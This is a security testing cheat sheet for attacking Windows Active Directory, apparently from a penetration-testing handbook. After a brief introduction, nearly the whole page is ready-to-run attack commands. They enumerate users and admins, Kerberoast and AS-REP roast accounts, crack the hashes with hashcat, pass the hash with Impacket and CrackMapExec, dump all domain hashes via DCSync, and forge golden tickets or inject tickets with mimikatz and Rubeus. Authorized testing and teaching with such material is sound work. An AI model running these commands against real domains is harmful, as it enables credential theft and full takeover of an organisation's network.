---
title: "Active Directory Cheat Sheet: Enumeration and Credential Attacks"
description: >-
  Active Directory testing commands for domain enumeration, Kerberoasting, AS-REP roasting, pass-the-hash, DCSync and forged or reused tickets.
icon: microsoft
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Active Directory

## Active Directory & Kerberos — Cheat Sheet

{% hint style="info" %}
**What is Active Directory?**

Active Directory is Microsoft's identity and policy platform for Windows domains. Its Kerberos tickets, directory permissions, and trust relationships create paths that can be mapped and assessed from a domain foothold.
{% endhint %}

Replace `domain.com`, example identities, `192.0.2.20`, and uppercase hash or ticket values with the matching domain data. Impacket examples assume the named scripts are available locally; Rubeus and Mimikatz commands run from their executable directory. LDAP anonymous searches can be denied, and AD PowerShell cmdlets require the ActiveDirectory module. Replication, ticket impersonation, and remote execution each require the relevant account permissions and target configuration.

<details open>

<summary>Enumeration</summary>

{% code title="List all domain users" overflow="wrap" %}
```batch
net user /domain
```
{% endcode %}

{% code title="List Domain Admins group members" overflow="wrap" %}
```text
net group "Domain Admins" /domain
```
{% endcode %}

{% code title="List domain controllers" overflow="wrap" %}
```text
nltest /dclist:<domain>
```
{% endcode %}

{% code title="PowerShell: enumerate all AD users" overflow="wrap" %}
```powershell
Get-ADUser -Filter * -Properties * | Select Name,SamAccountName,Enabled
```
{% endcode %}

{% code title="PowerShell: Domain Admins members" overflow="wrap" %}
```powershell
Get-ADGroupMember "Domain Admins" | Select Name,SamAccountName
```
{% endcode %}

{% code title="LDAP enumeration of users" overflow="wrap" %}
```text
ldapsearch -H ldap://<DC_IP> -x -b "dc=domain,dc=com" "(objectClass=user)" sAMAccountName
```
{% endcode %}

{% code title="BloodHound collection" overflow="wrap" %}
```bash
bloodhound-python -u user -p pass -d domain.com -c All --zip
```
{% endcode %}

If the command above fails, specify the domain controller and DNS server explicitly. Replace `DC01.domain.com` and `<DC_IP>` with your domain controller's hostname and IP address.

{% code title="BloodHound collection: explicit DC and DNS" overflow="wrap" %}
```bash
bloodhound-python -u 'user' -p 'password' -d domain.com -dc DC01.domain.com -ns <DC_IP> -c All --zip
```
{% endcode %}

</details>

<details open>

<summary>Kerberoasting</summary>

{% code title="impacket: get TGS hashes" overflow="wrap" %}
```bash
python3 GetUserSPNs.py domain.com/user:password -dc-ip <DC_IP> -request
```
{% endcode %}

{% code title="Windows: Kerberoast all SPNs" overflow="wrap" %}
```batch
Rubeus.exe kerberoast /outfile:hashes.txt
```
{% endcode %}

{% code title="Crack TGS-REP hashes offline" overflow="wrap" %}
```bash
hashcat -m 13100 -a 0 hashes.txt rockyou.txt
```
{% endcode %}

</details>

<details open>

<summary>AS-REP Roasting</summary>

{% code title="Get AS-REP for accounts with no pre-auth" overflow="wrap" %}
```bash
python3 GetNPUsers.py domain.com/ -dc-ip <DC_IP> -usersfile users.txt -no-pass
```
{% endcode %}

{% code title="Windows AS-REP roasting" overflow="wrap" %}
```batch
Rubeus.exe asreproast /outfile:asrep_hashes.txt
```
{% endcode %}

{% code title="Crack AS-REP hashes" overflow="wrap" %}
```bash
hashcat -m 18200 -a 0 asrep_hashes.txt rockyou.txt
```
{% endcode %}

</details>

<details open>

<summary>Pass-the-Hash</summary>

{% code title="impacket: PtH with psexec" overflow="wrap" %}
```bash
python3 psexec.py -hashes :NTLM_HASH domain/user@target
```
{% endcode %}

{% code title="CrackMapExec: PtH SMB" overflow="wrap" %}
```bash
crackmapexec smb target -u user -H NTLM_HASH
```
{% endcode %}

{% code title="impacket: PtH WMI exec" overflow="wrap" %}
```bash
python3 wmiexec.py -hashes :NTLM_HASH domain/user@target
```
{% endcode %}

</details>

<details open>

<summary>DCSync</summary>

{% code title="Dump all domain hashes" overflow="wrap" %}
```bash
python3 secretsdump.py domain/user:pass@<DC_IP>
```
{% endcode %}

{% code title="DCSync for KRBTGT hash" overflow="wrap" %}
```text
mimikatz # lsadump::dcsync /domain:domain.com /user:krbtgt
```
{% endcode %}

</details>

<details open>

<summary>Golden Ticket</summary>

{% code title="Create + inject golden ticket" overflow="wrap" %}
```text
mimikatz # kerberos::golden /user:Administrator /domain:domain.com /sid:<SID> /krbtgt:<NTLM> /ptt
```
{% endcode %}

{% code title="Inject existing ticket" overflow="wrap" %}
```text
mimikatz # kerberos::ptt ticket.kirbi
```
{% endcode %}

</details>

<details open>

<summary>Pass-the-Ticket</summary>

{% code title="Inject ticket into current session" overflow="wrap" %}
```batch
Rubeus.exe ptt /ticket:<base64_ticket>
```
{% endcode %}

{% code title="Get service ticket" overflow="wrap" %}
```bash
python3 getST.py -spn cifs/<target> -impersonate Administrator domain.com/user:pass
```
{% endcode %}

</details>
